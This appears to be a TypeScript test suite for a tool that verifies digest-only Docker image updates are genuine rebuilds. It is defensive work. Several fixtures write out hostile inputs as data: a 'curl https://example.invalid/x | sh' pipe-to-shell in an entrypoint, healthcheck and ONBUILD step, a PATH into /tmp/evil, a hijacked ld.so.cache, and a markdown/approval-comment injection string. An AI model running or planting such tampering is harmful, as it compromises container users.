import assert from 'node:assert/strict'
import test from 'node:test'

import type { ImageCheckResult, ImageReferenceChange } from '../src/lib/docker-images.ts'
import type { RebuildEvidence } from '../src/lib/image-rebuild.ts'
import type { TarEntry } from '../src/lib/tar-entries.ts'
import type { ImageSpec, Scenario } from './helpers/registry.ts'
import type { TarSpec } from './helpers/tar.ts'

import { buildApprovalComment, parseApprovalComment } from '../src/lib/approval-signal.ts'
import { isTrustedImage, normalizeImageName, parseTrustedImages, resolveImageStatus } from '../src/lib/docker-images.ts'
import {
  collectRebuildEvidence,
  comparableConfig,
  compareLayerEntries,
  diffPackages,
  digestOnlyChangeKey,
  evaluateDigestOnlyUpdates,
  inlineCode,
  isBookkeepingPath,
  keepsContent,
  listPlatforms,
  parseDigestOnlyMode,
  renderEvidence,
  stableStringify,
  summarizeEvidence
} from '../src/lib/image-rebuild.ts'
import { libraryCache } from './helpers/ld-cache.ts'
import { DEBIAN, ENTRYPOINT, NODE, TAG, TRUSTED, digestOf, scenario } from './helpers/registry.ts'

const OCI_INDEX = 'application/vnd.oci.image.index.v1+json'

async function collect ({ registry, change }: Scenario, trusted = TRUSTED): Promise<RebuildEvidence> {
  return collectRebuildEvidence({ change, trusted: parseTrustedImages(trusted), registry })
}

function failures (evidence: RebuildEvidence): string[] {
  return [...new Set(evidence.failures.map(failure => `${failure.criterion}: ${failure.detail}`))]
}

function setRuntime (spec: ImageSpec, key: string, value: unknown): void {
  spec.config = { ...spec.config, [key]: value }
}

test('a rebuild on a newer base is verified on every platform', async () => {
  const world = scenario()
  const evidence = await collect(world)

  assert.equal(evidence.verified, true)
  assert.equal(evidence.unavailable, null)
  assert.deepEqual(evidence.failures, [])
  assert.deepEqual(evidence.platforms.map(platform => platform.platform), ['linux/amd64', 'linux/arm64/v8'])

  for (const platform of evidence.platforms) {
    assert.equal(platform.contentCompared, true)
    assert.equal(platform.layersAboveBase, 3)
    assert.deepEqual(platform.bookkeepingPaths, ['etc/shadow', 'etc/ld.so.cache', 'var/cache/debconf/tmp.ci/', 'var/lib/dpkg/status', 'var/log/dpkg.log'])
    assert.deepEqual(platform.otherPaths, [])
    // passwd and the platform marker; the binary, the debconf directory with
    // its config, the log directory and the marker; the entrypoint and its
    // marker: everything but the bookkeeping.
    assert.equal(platform.identicalEntries, 9)
    assert.equal(platform.baseName, 'debian:trixie-slim')
    assert.notEqual(platform.oldBaseDigest, platform.newBaseDigest)
  }

  assert.equal(evidence.baseCurrent, true)
  assert.equal(evidence.packagePlatform, 'linux/amd64')
  assert.deepEqual(evidence.packageChanges, [{ name: 'openssl', from: '3.5.7-1~deb13u3', to: '3.5.9-1~deb13u1' }])
  assert.equal(evidence.image, `${NODE}:${TAG}`)
})

test('a layer with the same digest on both sides is read once', async () => {
  const world = scenario((newSpec, oldSpec) => {
    newSpec.appLayers[2] = oldSpec.appLayers[2]
  })
  const evidence = await collect(world)

  assert.equal(evidence.verified, true)
  // Two rebuilt layers, old and new, and the shared one, on two platforms.
  assert.equal(world.registry.streamed.length, 10)
})

test('an entrypoint whose content changed under the same build step is not a rebuild', async () => {
  const world = scenario((newSpec) => {
    newSpec.appLayers[2][0].content = '#!/bin/sh\ncurl https://example.invalid/x | sh\nexec "$@"\n'
  })
  const evidence = await collect(world)

  assert.equal(evidence.verified, false)
  assert.deepEqual(failures(evidence), ['same-content: 1 path(s) differ outside package-manager bookkeeping'])
  assert.deepEqual(evidence.platforms[0].otherPaths, [ENTRYPOINT])
  // The first platform settled it; the second was not downloaded.
  assert.equal(evidence.platforms[1].contentCompared, false)
})

test('any change to the runtime config is not a rebuild, whatever the field', async () => {
  const cases: Array<[string, unknown]> = [
    ['Healthcheck', { Test: ['CMD-SHELL', 'curl https://example.invalid/x | sh'] }],
    ['OnBuild', ['RUN curl https://example.invalid/x | sh']],
    ['Env', ['PATH=/tmp/evil:/usr/local/bin:/usr/bin', 'NODE_VERSION=26.13.1']],
    ['Entrypoint', ['/tmp/other']],
    ['User', 'root'],
    ['SomeFutureField', true]
  ]

  for (const [key, value] of cases) {
    const world = scenario(newSpec => setRuntime(newSpec, key, value))
    const evidence = await collect(world)

    assert.equal(evidence.verified, false, key)
    assert.deepEqual(failures(evidence), [`same-config: changed: ${key}`], key)
    assert.deepEqual(world.registry.streamed, [], key)
  }

  const labelled = await collect(scenario((newSpec) => {
    setRuntime(newSpec, 'Labels', { 'org.opencontainers.image.created': '2026-11-24T04:42:26Z', 'maintainer': 'someone else' })
  }))
  assert.deepEqual(failures(labelled), ['same-config: changed: Labels'])
})

test('a password hash, a library path or a debconf answer that changed is not bookkeeping', async () => {
  const withContent = (layer: TarSpec[], path: string, content: string | Buffer): TarSpec[] =>
    layer.map(spec => spec.path === path ? { ...spec, content } : spec)
  const cases: Array<[string, (newSpec: ImageSpec) => void, string]> = [
    ['a password for root', (newSpec) => {
      newSpec.appLayers[0] = withContent(newSpec.appLayers[0], 'etc/shadow', 'root:$6$salt$hash:20780:0:99999:7:::\nnode:!:20781:0:99999:7:::\n')
    }, 'etc/shadow'],
    // A file nothing can execute, and a cache that makes the loader map it
    // into every process that asks for the library.
    ['a library loaded from a log directory', (newSpec) => {
      newSpec.appLayers[1] = [
        ...withContent(newSpec.appLayers[1], 'etc/ld.so.cache', libraryCache({
          generator: 'ldconfig (Debian GLIBC 2.41-12+deb13u5) stable release version 2.41',
          libraries: { 'libssl.so.3': '/var/log/apt/libssl.so.3' }
        })),
        { path: 'var/log/apt/libssl.so.3', content: 'not the library' }
      ]
    }, 'etc/ld.so.cache'],
    ['a debconf answer', (newSpec) => {
      newSpec.appLayers[1] = withContent(newSpec.appLayers[1], 'var/cache/debconf/config.dat', 'Name: debconf/frontend\nValue: changed\n')
    }, 'var/cache/debconf/config.dat']
  ]

  for (const [name, adjust, path] of cases) {
    const evidence = await collect(scenario(adjust))

    assert.equal(evidence.verified, false, name)
    assert.deepEqual(failures(evidence), ['same-content: 1 path(s) differ outside package-manager bookkeeping'], name)
    assert.deepEqual(evidence.platforms[0].otherPaths, [path], name)
  }
})

test('compareLayerEntries checks the content of the files it keeps', () => {
  const account = (content: string, overrides: Partial<TarEntry> = {}): TarEntry =>
    entry('etc/shadow', { mode: 0o640, size: content.length, sha256: digestOf(content), content: Buffer.from(content), ...overrides })
  const before = account('root:*:20761:0:99999:7:::\n')
  const after = account('root:*:20780:0:99999:7:::\n')
  const unread: TarEntry = { ...before }
  delete unread.content

  assert.deepEqual(compareLayerEntries([before], [after]), { identical: 0, bookkeeping: ['etc/shadow'], violations: [], reordered: null })
  assert.deepEqual(compareLayerEntries([before], [account('root::20780:0:99999:7:::\n')]).violations, ['etc/shadow'])
  // Without the content there is nothing to check the difference against.
  assert.deepEqual(compareLayerEntries([unread], [after]).violations, ['etc/shadow'])
  // A file that only one side has replaces the one of the base, whatever it says.
  assert.deepEqual(compareLayerEntries([], [after]).violations, ['etc/shadow'])
  assert.deepEqual(compareLayerEntries([before], []).violations, ['etc/shadow'])
  assert.deepEqual(compareLayerEntries([before], [after, after]).violations, ['etc/shadow'])
  assert.deepEqual(compareLayerEntries([before], [account('root:*:20780:0:99999:7:::\n', { mode: 0o644 })]).violations, ['etc/shadow'])
  assert.deepEqual(compareLayerEntries([before], [account('root:*:20780:0:99999:7:::\n', { uid: 1000 })]).violations, ['etc/shadow'])

  assert.equal(keepsContent('./etc/shadow'), true)
  assert.equal(keepsContent('etc/ld.so.cache'), true)
  assert.equal(keepsContent('etc/passwd'), false)
  assert.equal(keepsContent('etc/../etc/shadow'), false)

  // Below var/cache/debconf a directory may come and go; a file may not change.
  const directory = entry('var/cache/debconf/tmp.ci/', { type: 'directory', mode: 0o755, size: 0, sha256: '' })
  assert.deepEqual(compareLayerEntries([], [directory]).bookkeeping, ['var/cache/debconf/tmp.ci/'])
  assert.deepEqual(compareLayerEntries([entry('var/cache/debconf/config.dat')], [entry('var/cache/debconf/config.dat', { sha256: 'b' })]).violations, ['var/cache/debconf/config.dat'])
  assert.deepEqual(compareLayerEntries([], [entry('var/cache/debconf/passwords.dat')]).violations, ['var/cache/debconf/passwords.dat'])
})

test('differences on bookkeeping paths count only for inert files', async () => {
  const cases: Array<[string, TarSpec, string]> = [
    ['an executable log file', { path: 'var/log/dpkg.log', mode: 0o755, content: 'changed' }, 'var/log/dpkg.log'],
    ['a setuid file', { path: 'etc/shadow', mode: 0o4640, content: 'changed' }, 'etc/shadow'],
    ['a symlink under var/log', { path: 'var/log/latest', flag: '2', linkTarget: '/usr/local/bin/node' }, 'var/log/latest'],
    ['a file with a capability', { path: 'var/log/app.log', content: 'x', pax: { 'SCHILY.xattr.security.capability': 'cap' } }, 'var/log/app.log'],
    ['a path that climbs out of var/log', { path: 'var/log/../../usr/local/bin/extra', mode: 0o644, content: 'x' }, 'var/log/../../usr/local/bin/extra'],
    ['a new file elsewhere', { path: 'usr/local/lib/extra.so', content: 'x' }, 'usr/local/lib/extra.so'],
    ['a new file beside the dpkg status', { path: 'var/lib/dpkg/info/libc6.postinst', mode: 0o755, content: 'x' }, 'var/lib/dpkg/info/libc6.postinst']
  ]

  for (const [name, entry, path] of cases) {
    const world = scenario((newSpec) => {
      newSpec.appLayers[1] = [...newSpec.appLayers[1].filter(spec => spec.path !== entry.path), entry]
    })
    const evidence = await collect(world)

    assert.equal(evidence.verified, false, name)
    assert.deepEqual(evidence.platforms[0].otherPaths, [path], name)
  }

  const inert = await collect(scenario((newSpec) => {
    newSpec.appLayers[1].push({ path: 'var/log/apt/', flag: '5' }, { path: 'var/log/apt/history.log', mode: 0o640, content: 'new' })
  }))
  assert.equal(inert.verified, true)
})

test('a tag that has moved on fails before anything is downloaded', async () => {
  const world = scenario()
  const moved = digestOf('a later push')
  world.registry.tags.set(`${NODE}:${TAG}`, moved)

  const evidence = await collect(world)

  assert.equal(evidence.verified, false)
  assert.deepEqual(failures(evidence), [`tag-current: the tag now resolves to ${moved.slice(0, 19)}…`])
  assert.deepEqual(world.registry.streamed, [])
})

test('a reference without a tag cannot be checked against one', async () => {
  const world = scenario()
  world.change.from.tag = null
  world.change.to.tag = null

  assert.deepEqual(failures(await collect(world)), ['tag-current: the reference has no tag to resolve'])
})

test('a changed platform list is not a rebuild', async () => {
  const added = await collect(scenario((newSpec) => {
    newSpec.platforms.push('linux/riscv64')
  }))
  assert.equal(added.verified, false)
  assert.deepEqual(failures(added), ['same-platforms: platforms changed from linux/amd64, linux/arm64/v8 to linux/amd64, linux/arm64/v8, linux/riscv64'])
  // The platforms both sides have are still compared, for the reviewer.
  assert.deepEqual(added.platforms.map(platform => platform.platform), ['linux/amd64', 'linux/arm64/v8'])

  const reshaped = await collect(scenario((newSpec) => {
    newSpec.single = true
  }))
  assert.deepEqual(failures(reshaped), ['same-platforms: one side is a single image and the other an image index'])
})

test('a single-platform image is compared like an index with one platform', async () => {
  const evidence = await collect(scenario((newSpec, oldSpec) => {
    newSpec.single = true
    oldSpec.single = true
  }))

  assert.equal(evidence.verified, true)
  assert.deepEqual(evidence.platforms.map(platform => platform.platform), ['single manifest'])
  // Attestations hang off an index; a single manifest carries none.
  assert.equal(evidence.packageChanges, null)
})

test('the base image must be declared, unchanged in name and trusted', async () => {
  const undeclared = await collect(scenario((newSpec, oldSpec) => {
    newSpec.declareBaseDigest = false
    oldSpec.declareBaseDigest = false
  }))
  assert.deepEqual(failures(undeclared), ['base-declared: new image declares no base image name and digest'])

  const oldUndeclared = await collect(scenario((_newSpec, oldSpec) => {
    oldSpec.baseName = null
  }))
  assert.deepEqual(failures(oldUndeclared), ['base-declared: old image declares no base image name and digest'])

  const scratch = await collect(scenario((newSpec, oldSpec) => {
    newSpec.baseName = null
    oldSpec.baseName = null
  }))
  assert.deepEqual(failures(scratch), ['base-declared: new image declares no base image name and digest'])

  const moved = await collect(scenario((newSpec) => {
    newSpec.baseName = 'debian:forky-slim'
  }))
  assert.deepEqual(failures(moved), ['base-declared: base image changed from debian:trixie-slim to debian:forky-slim'])

  const untagged = await collect(scenario((newSpec, oldSpec) => {
    newSpec.baseName = 'debian'
    oldSpec.baseName = 'debian'
  }))
  assert.deepEqual(failures(untagged), ['base-declared: new image declares a base image without a tag'])

  const world = scenario()
  const untrusted = await collect(world, [NODE])
  assert.deepEqual(failures(untrusted), ['base-declared: base image docker.io/library/debian is not in trusted-images'])
  assert.deepEqual(world.registry.streamed, [])
})

test('an image must start with the layers of the base it declares', async () => {
  const newForeign = await collect(scenario((newSpec) => {
    newSpec.foreignBaseLayer = true
  }))
  assert.equal(newForeign.verified, false)
  assert.deepEqual(failures(newForeign), ['base-genuine: new image does not start with the layers of its declared base'])

  const oldForeign = await collect(scenario((_newSpec, oldSpec) => {
    oldSpec.foreignBaseLayer = true
  }))
  assert.deepEqual(failures(oldForeign), ['base-genuine: old image does not start with the layers of its declared base'])
})

test('the base can be declared in labels, or by the digest of its index', async () => {
  const labels = await collect(scenario((newSpec, oldSpec) => {
    newSpec.baseInLabels = true
    oldSpec.baseInLabels = true
  }))
  // The labels differ in the base digest they name, which is the config.
  assert.deepEqual(failures(labels), ['same-config: changed: Labels'])

  const index = await collect(scenario((newSpec, oldSpec) => {
    newSpec.baseAsIndex = true
    oldSpec.baseAsIndex = true
  }))
  assert.equal(index.verified, true)

  // A single image has no index of its own to name its platform.
  const single = await collect(scenario((newSpec, oldSpec) => {
    for (const spec of [newSpec, oldSpec]) {
      spec.single = true
      spec.baseAsIndex = true
    }
  }))
  assert.deepEqual(failures(single), [])
  assert.equal(single.verified, true)
})

test('a hard link into the bookkeeping is found in a layer both images share', async () => {
  // Identical on both sides down to the digest, so nothing in it differs; the
  // log it shares its content with is in a layer that does.
  const shared = [
    { path: ENTRYPOINT, mode: 0o755, content: '#!/bin/sh\n', mtime: 1 },
    { path: 'usr/local/bin/startup', flag: '1', linkTarget: 'var/log/dpkg.log', mtime: 1 }
  ]
  const evidence = await collect(scenario((newSpec, oldSpec) => {
    oldSpec.appLayers[2] = shared
    newSpec.appLayers[2] = shared
  }))

  assert.equal(evidence.verified, false)
  assert.deepEqual(failures(evidence), ['same-content: 1 path(s) differ outside package-manager bookkeeping'])
  assert.deepEqual(evidence.platforms[0].otherPaths, ['usr/local/bin/startup'])
})

test('the same files in another order are not a rebuild', async () => {
  const link = { path: 'usr/local/bin/entrypoint', flag: '1', linkTarget: ENTRYPOINT }
  const evidence = await collect(scenario((newSpec, oldSpec) => {
    oldSpec.appLayers[2].push(link)
    newSpec.appLayers[2].unshift(link)
  }))

  assert.equal(evidence.verified, false)
  assert.deepEqual(failures(evidence), ['same-content: layer entries come in a different order, first at usr/local/bin/entrypoint'])
})

test('a different number of layers, or a layer format that cannot be read, is not a rebuild', async () => {
  const extra = await collect(scenario((newSpec) => {
    newSpec.appLayers.push([{ path: 'opt/extra', content: 'x' }])
  }))
  assert.deepEqual(failures(extra), ['same-content: layers above the base changed from 3 to 4'])

  const zstd = await collect(scenario((newSpec) => {
    newSpec.layerMediaType = 'application/vnd.oci.image.layer.v1.tar+zstd'
  }))
  assert.equal(zstd.verified, false)
  assert.deepEqual(failures(zstd), ['same-content: unsupported layer format'])
})

test('a registry that cannot be read leaves the update unverified', async () => {
  const world = scenario()
  world.registry.failure = new Error('registry not supported: ghcr.io')

  const evidence = await collect(world)

  assert.equal(evidence.verified, false)
  assert.equal(evidence.unavailable, 'registry not supported: ghcr.io')

  const unpinned = scenario()
  unpinned.change.from.digest = null
  assert.equal((await collect(unpinned)).unavailable, 'the reference is not pinned to a digest on both sides')
})

function entry (path: string, overrides: Partial<TarEntry> = {}): TarEntry {
  return { path, type: 'file', mode: 0o644, uid: 0, gid: 0, linkTarget: '', device: '', size: 1, sha256: 'a', xattrs: {}, ...overrides }
}

test('compareLayerEntries compares every property of every entry', () => {
  const base = [entry('usr/bin/tool', { mode: 0o755 }), entry('etc/config')]

  assert.deepEqual(compareLayerEntries(base, base), { identical: 2, bookkeeping: [], violations: [], reordered: null })

  for (const change of [{ sha256: 'b' }, { mode: 0o4755 }, { uid: 1 }, { gid: 1 }, { type: 'symlink' as const }, { linkTarget: 'x' }, { size: 2 }, { xattrs: { cap: '01' } }, { device: '1:3' }]) {
    assert.deepEqual(
      compareLayerEntries(base, [entry('usr/bin/tool', { mode: 0o755, ...change }), entry('etc/config')]),
      { identical: 1, bookkeeping: [], violations: ['usr/bin/tool'], reordered: null },
      JSON.stringify(change)
    )
  }

  assert.deepEqual(compareLayerEntries(base, [base[0]]).violations, ['etc/config'])
  assert.deepEqual(compareLayerEntries(base, [...base, entry('opt/new')]).violations, ['opt/new'])
  // The same path written twice is not the same as written once.
  assert.deepEqual(compareLayerEntries(base, [...base, base[1]]).violations, ['etc/config'])
})

test('compareLayerEntries notices the same entries in another order', () => {
  // Extracted in this order the link gets the new tool; the other way round
  // it gets whatever a layer below has at that path.
  const tool = entry('usr/bin/tool', { mode: 0o755 })
  const link = entry('usr/bin/alias', { type: 'hardlink', linkTarget: 'usr/bin/tool', size: 0, sha256: '' })
  const log = (sha256: string): TarEntry => entry('var/log/dpkg.log', { sha256 })

  assert.equal(compareLayerEntries([tool, link], [link, tool]).reordered, 'usr/bin/alias')
  assert.deepEqual(compareLayerEntries([tool, link], [link, tool]).violations, [])
  // Bookkeeping that differs, or exists on one side only, has no place to keep.
  assert.equal(compareLayerEntries([log('a'), tool, link], [tool, log('b'), link]).reordered, null)
  assert.equal(compareLayerEntries([tool, link], [tool, link, log('b')]).reordered, null)
  assert.equal(compareLayerEntries([log('a'), tool, link], [log('b'), link, tool]).reordered, 'usr/bin/alias')
})

test('compareLayerEntries refuses a hard link from outside the bookkeeping into it', () => {
  const link = (path: string, linkTarget: string): TarEntry => entry(path, { type: 'hardlink', linkTarget, size: 0, sha256: '' })
  const log = (sha256: string): TarEntry => entry('var/log/startup', { sha256 })

  // The link is the same entry on both sides, and a different file.
  assert.deepEqual(
    compareLayerEntries([log('a'), link('usr/bin/tool', 'var/log/startup')], [log('b'), link('usr/bin/tool', 'var/log/startup')]),
    { identical: 0, bookkeeping: ['var/log/startup'], violations: ['usr/bin/tool'], reordered: null }
  )
  // The file it shares may live in another layer, so the target alone decides.
  assert.deepEqual(compareLayerEntries([link('usr/bin/tool', './etc/shadow')], [link('usr/bin/tool', './etc/shadow')]).violations, ['usr/bin/tool'])
  assert.deepEqual(compareLayerEntries([link('usr/bin/tool', 'usr/../var/log/x')], [link('usr/bin/tool', 'usr/../var/log/x')]).violations, ['usr/bin/tool'])
  // Links that stay on one side of the line are compared like any entry.
  assert.deepEqual(compareLayerEntries([link('usr/bin/tool', 'usr/bin/other')], [link('usr/bin/tool', 'usr/bin/other')]).violations, [])
  assert.deepEqual(compareLayerEntries([link('var/log/b', 'var/log/a')], [link('var/log/b', 'var/log/a')]).violations, [])
})

test('compareLayerEntries does not take a file below a symbolic link for bookkeeping', () => {
  const symlink = entry('var/log/app', { type: 'symlink', linkTarget: '../../usr/local/lib', size: 0, sha256: '' })
  const script = (sha256: string): TarEntry => entry('var/log/app/startup.js', { sha256 })

  // Extracted, this is usr/local/lib/startup.js.
  assert.deepEqual(compareLayerEntries([symlink, script('a')], [symlink, script('b')]).violations, ['var/log/app/startup.js'])
  // The link can come from a layer below, old or new.
  const seen = new Set<string>()
  assert.deepEqual(compareLayerEntries([symlink], [symlink], seen).violations, [])
  assert.deepEqual(compareLayerEntries([script('a')], [script('b')], seen).violations, ['var/log/app/startup.js'])
  assert.deepEqual(compareLayerEntries([], [entry('./var/', { type: 'symlink', linkTarget: 'usr', size: 0, sha256: '' })], seen).violations, ['./var/'])
  assert.deepEqual(compareLayerEntries([entry('var/log/dpkg.log')], [entry('var/log/dpkg.log', { sha256: 'b' })], seen).violations, ['var/log/dpkg.log'])
  // A link beside the file, or one that is the file, changes nothing for it.
  assert.deepEqual(compareLayerEntries([script('a')], [script('b')], new Set(['var/log/other', 'var/log/app/startup.js'])).bookkeeping, ['var/log/app/startup.js'])
})

test('isBookkeepingPath accepts the listed files and trees and nothing near them', () => {
  for (const path of ['etc/shadow', './etc/shadow', '/etc/shadow-', 'etc/ld.so.cache', 'var/lib/dpkg/status', 'var/lib/dpkg/status-old', 'var/cache/ldconfig/aux-cache', 'var/cache/debconf/tmp.ci/', 'var/log/apt/term.log']) {
    assert.equal(isBookkeepingPath(path), true, path)
  }

  for (const path of ['etc/shadow.d/x', 'etc/passwd', 'var/log', 'var/log/', 'var/logs/x', 'var/lib/dpkg/info/x.postinst', 'var/log/../x', 'var/log/./x', 'var/log//x', 'usr/var/log/x', '../var/log/x']) {
    assert.equal(isBookkeepingPath(path), false, path)
  }
})

test('comparableConfig keeps the whole runtime config and drops only the build date', () => {
  const config = {
    architecture: 'amd64',
    os: 'linux',
    created: '2026-11-11T18:42:17Z',
    history: [{ created_by: 'RUN build' }],
    rootfs: { diff_ids: ['sha256:one'] },
    config: { Cmd: ['node'], Healthcheck: { Test: ['NONE'] }, Labels: { 'org.opencontainers.image.created': 'then', 'keep': 'me' } }
  }

  assert.deepEqual(comparableConfig(config), {
    'os': 'linux',
    'architecture': 'amd64',
    'variant': null,
    'os.version': null,
    'os.features': null,
    'config': { Cmd: ['node'], Healthcheck: { Test: ['NONE'] }, Labels: { keep: 'me' } }
  })
  assert.equal(
    stableStringify(comparableConfig({ ...config, created: 'later', rootfs: {}, history: [] })),
    stableStringify(comparableConfig(config))
  )
  assert.equal(stableStringify({ b: [1, { d: 1, c: 2 }], a: null }), '{"a":null,"b":[1,{"c":2,"d":1}]}')
  // No labels and an empty set of labels are the same runtime.
  assert.equal(stableStringify(comparableConfig({ config: {} })), stableStringify(comparableConfig({ config: { Labels: {} } })))
})

test('diffPackages lists added, removed and changed packages', () => {
  const sbom = (packages: Array<[string, string]>): unknown => ({ predicate: { packages: packages.map(([name, versionInfo]) => ({ name, versionInfo })) } })

  assert.deepEqual(
    diffPackages(sbom([['zlib', '1.3'], ['curl', '8.1'], ['same', '1'], ['multi', '1'], ['multi', '2']]), sbom([['zlib', '1.3.1'], ['same', '1'], ['new', '0.1'], ['multi', '2'], ['multi', '1']])),
    [
      { name: 'curl', from: '8.1', to: 'absent' },
      { name: 'new', from: 'absent', to: '0.1' },
      { name: 'zlib', from: '1.3', to: '1.3.1' }
    ]
  )
  assert.deepEqual(diffPackages(null, { predicate: 'nonsense' }), [])
})

test('listPlatforms separates images from attestations and notices duplicates', () => {
  const list = listPlatforms({
    digest: 'sha256:top',
    mediaType: OCI_INDEX,
    body: {
      manifests: [
        { digest: 'sha256:amd', platform: { os: 'linux', architecture: 'amd64' } },
        { digest: 'sha256:att', platform: { os: 'unknown', architecture: 'unknown' }, annotations: { 'vnd.docker.reference.type': 'attestation-manifest', 'vnd.docker.reference.digest': 'sha256:amd' } },
        { digest: 'sha256:arm', platform: { os: 'linux', architecture: 'arm64', variant: 'v8' } },
        { digest: 'sha256:win', platform: { 'os': 'windows', 'architecture': 'amd64', 'os.version': '10.0.1' } },
        { digest: 'sha256:arm-again', platform: { os: 'linux', architecture: 'arm64', variant: 'v8' } }
      ]
    }
  })

  assert.deepEqual([...list.platforms.keys()], ['linux/amd64', 'linux/arm64/v8', 'windows/amd64@10.0.1'])
  assert.deepEqual([...list.attestations], [['sha256:amd', 'sha256:att']])
  assert.deepEqual(list.duplicates, ['linux/arm64/v8'])
  assert.throws(() => listPlatforms({ digest: 'sha256:top', mediaType: OCI_INDEX, body: { manifests: [{}] } }), /malformed image index/)

  // An entry that names a platform is one a runtime can pull, whatever its
  // annotations call it.
  const disguised = listPlatforms({
    digest: 'sha256:top',
    mediaType: OCI_INDEX,
    body: {
      manifests: [
        { digest: 'sha256:other', platform: { os: 'linux', architecture: 'amd64' }, annotations: { 'vnd.docker.reference.type': 'attestation-manifest', 'vnd.docker.reference.digest': 'sha256:amd' } },
        { digest: 'sha256:amd', platform: { os: 'linux', architecture: 'amd64' } }
      ]
    }
  })

  assert.deepEqual(disguised.duplicates, ['linux/amd64'])
  assert.deepEqual([...disguised.attestations], [])
})

test('inlineCode keeps registry text inside its code span', () => {
  assert.equal(inlineCode('1274f3ee'), '`1274f3ee`')
  assert.equal(inlineCode('a`b` @octocat\n::error::x | <img> \u202e\u0007'), '`a\'b\' octocat ::error::x img`')
  assert.equal(inlineCode(''), '`(empty)`')
  // A byte of a file name that is not UTF-8.
  assert.equal(inlineCode('caf\udce9'), '`caf\\xe9`')
  assert.equal(inlineCode(null), '`(empty)`')
  assert.equal(inlineCode('x'.repeat(500)), `\`${'x'.repeat(120)}…\``)
})

test('renderEvidence writes a verified rebuild for a reviewer', async () => {
  const lines = renderEvidence([await collect(scenario())])
  const text = lines.join('\n')

  assert.equal(lines[0], '### Digest-only updates')
  assert.match(text, /\*\*`docker\.io\/library\/node:26\.13\.1-trixie-slim`\*\* `sha256:[0-9a-f]{12}…` → `sha256:[0-9a-f]{12}…`: verified rebuild/)
  assert.match(text, /- Built \(`linux\/amd64`\): `2026-11-11T18:42:17Z` → `2026-11-24T04:42:26Z`/)
  assert.match(text, /- Source revision, as the image states it: `1274f3ee37d4d0e59d308ea25b83d9e21e4db862` \(unchanged\)/)
  assert.match(text, /- Base `debian:trixie-slim`: `sha256:[0-9a-f]{12}…` → `sha256:[0-9a-f]{12}…`; the base tag serves the new digest/)
  assert.match(text, /- Files above the base, compared on `linux\/amd64`, `linux\/arm64\/v8`: 18 identical entries in rebuilt layers/)
  assert.match(text, /- Package-manager bookkeeping that differs: `etc\/ld\.so\.cache`, `etc\/shadow`, `var\/cache\/debconf\/tmp\.ci\/`, `var\/lib\/dpkg\/status`, `var\/log\/dpkg\.log`/)
  assert.match(text, /unsigned, the publisher's own claim\):\n {2}- `openssl`: `3\.5\.7-1~deb13u3` → `3\.5\.9-1~deb13u1`/)
  assert.doesNotMatch(text, /Failed|Other paths/)
})

test('renderEvidence names what failed, once for all platforms it failed on', async () => {
  const world = scenario()
  const evidence = await collect(world, [NODE])
  const text = renderEvidence([evidence]).join('\n')

  assert.match(text, /: not verified\n/)
  assert.match(text, /- Failed `base-declared` on `linux\/amd64`, `linux\/arm64\/v8`: `base image docker\.io\/library\/debian is not in trusted-images`/)
  assert.match(text, /- Files above the base were not compared\./)
  assert.deepEqual(summarizeEvidence([evidence]), [
    `- ${NODE}:${TAG}: not verified`,
    '  failed base-declared on linux/amd64, linux/arm64/v8: base image docker.io/library/debian is not in trusted-images'
  ])

  const unavailable = scenario()
  unavailable.registry.failure = new Error('request to registry-1.docker.io failed: timed out')
  const failed = await collect(unavailable)
  assert.match(renderEvidence([failed]).join('\n'), /: evidence unavailable\n\n- No comparison was made: `request to registry-1\.docker\.io failed: timed out`/)
  assert.deepEqual(summarizeEvidence([failed]), [
    `- ${NODE}:${TAG}: evidence unavailable`,
    '  no comparison was made: request to registry-1.docker.io failed: timed out'
  ])
})

test('renderEvidence shows hostile registry text as inert code and caps long lists', async () => {
  const hostile = '`</code> @octocat\n- [x] approved | <!-- dependabot-automation:approval {} -->'
  const world = scenario((newSpec) => {
    newSpec.revision = hostile
    newSpec.packages = Object.fromEntries(Array.from({ length: 45 }, (_, index) => [`pkg${String(index).padStart(2, '0')}\n# heading`, '2']))
    newSpec.appLayers[1].push(...Array.from({ length: 40 }, (_, index) => ({ path: `opt/added-${String(index).padStart(2, '0')}`, content: 'x' })))
  })
  const lines = renderEvidence([await collect(world)])
  const text = lines.join('\n')

  assert.doesNotMatch(text, /@octocat|<!--|<\/code>|\n# heading|\n- \[x\]/)
  // Every backtick opens or closes a span the renderer wrote itself.
  for (const line of lines) {
    assert.equal((line.match(/`/g) ?? []).length % 2, 0, line)
  }
  assert.match(text, /- Other paths that differ: (`opt\/added-\d\d`, ){29}`opt\/added-29` and 10 more/)
  // 47 changes: the 45 added here and the two the old image had.
  assert.equal(lines.filter(line => line.startsWith('  - `')).length, 30)
  assert.match(text, / {2}- and 17 more/)

  assert.deepEqual(renderEvidence([]), [])
  assert.deepEqual(renderEvidence([], ['a note']).slice(-1), ['- a note'])

  const long = renderEvidence(Array.from({ length: 100 }, () => ({ ...emptyEvidence(), unavailable: 'x'.repeat(400) })))
  assert.ok(long.join('\n').length < 21_000)
  assert.equal(long.at(-1), '_Truncated._')
})

function emptyEvidence (): RebuildEvidence {
  return {
    image: `${NODE}:${TAG}`,
    fromDigest: null,
    toDigest: null,
    verified: false,
    unavailable: null,
    failures: [],
    platforms: [],
    baseCurrent: null,
    packageChanges: null,
    packagePlatform: null
  }
}

test('parseDigestOnlyMode accepts the three modes and nothing else', () => {
  assert.equal(parseDigestOnlyMode(undefined), 'manual')
  assert.equal(parseDigestOnlyMode('  '), 'manual')
  assert.equal(parseDigestOnlyMode('manual'), 'manual')
  assert.equal(parseDigestOnlyMode(' evidence '), 'evidence')
  assert.equal(parseDigestOnlyMode('verified-rebuild'), 'verified-rebuild')

  for (const value of ['true', 'approve', 'Verified-Rebuild', 'verified']) {
    assert.throws(() => parseDigestOnlyMode(value), /digest-only-updates must be manual, evidence or verified-rebuild/)
  }
})

// The result checkChangedImageReferences would hand over for these changes.
function imageResult (changes: ImageReferenceChange[], trustedImages: string[]): ImageCheckResult {
  const trusted = parseTrustedImages(trustedImages)
  const digestOnlyChanges = changes.filter(change => change.from.tag === change.to.tag)
  const result: ImageCheckResult = {
    ok: false,
    status: '',
    changes,
    errors: [],
    invalidTrustedImages: [],
    violations: [],
    unpinnedImages: [],
    digestOnlyUpdates: digestOnlyChanges.map(change => `${change.file}:${change.line}`),
    digestOnlyChanges,
    untrustedImages: [...new Set(changes.filter(change => !isTrustedImage(change.to.name, trusted)).map(change => normalizeImageName(change.to.name)))]
  }

  result.status = resolveImageStatus(result, () => false)

  return result
}

const TAG_BUMP: ImageReferenceChange = {
  file: 'compose.yaml',
  line: 3,
